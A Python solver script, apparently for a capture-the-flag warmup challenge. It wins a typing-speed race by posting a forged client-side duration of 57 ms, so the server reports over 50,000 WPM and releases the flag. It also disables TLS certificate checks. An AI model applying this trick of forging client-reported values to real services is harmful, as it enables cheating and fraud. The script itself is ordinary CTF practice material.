#!/usr/bin/env python3
"""mechanical keyboard (id 71) — solveur.

Le client envoie au serveur le texte exact et une duree en millisecondes ;
le serveur calcule les WPM et renvoie le flag si le record de 50 000 WPM est
battu. On recupere une course (texte + jeton signe), puis on poste le texte
complet avec duration_ms=57 (~50 105 WPM pour 238 caracteres).
"""
import requests, urllib3, sys
urllib3.disable_warnings()

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://warmup-mechanical-keyboard.challenges.bsides.shellmates.club"
s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})
race = s.get(BASE + "/api/race").json()
payload = {"race": race["race"], "text": race["text"], "duration_ms": 57}
r = s.post(BASE + "/api/result", json=payload)
print(r.status_code, r.text)
if r.ok and r.json().get("flag"):
    print("[+] FLAG:", r.json()["flag"])
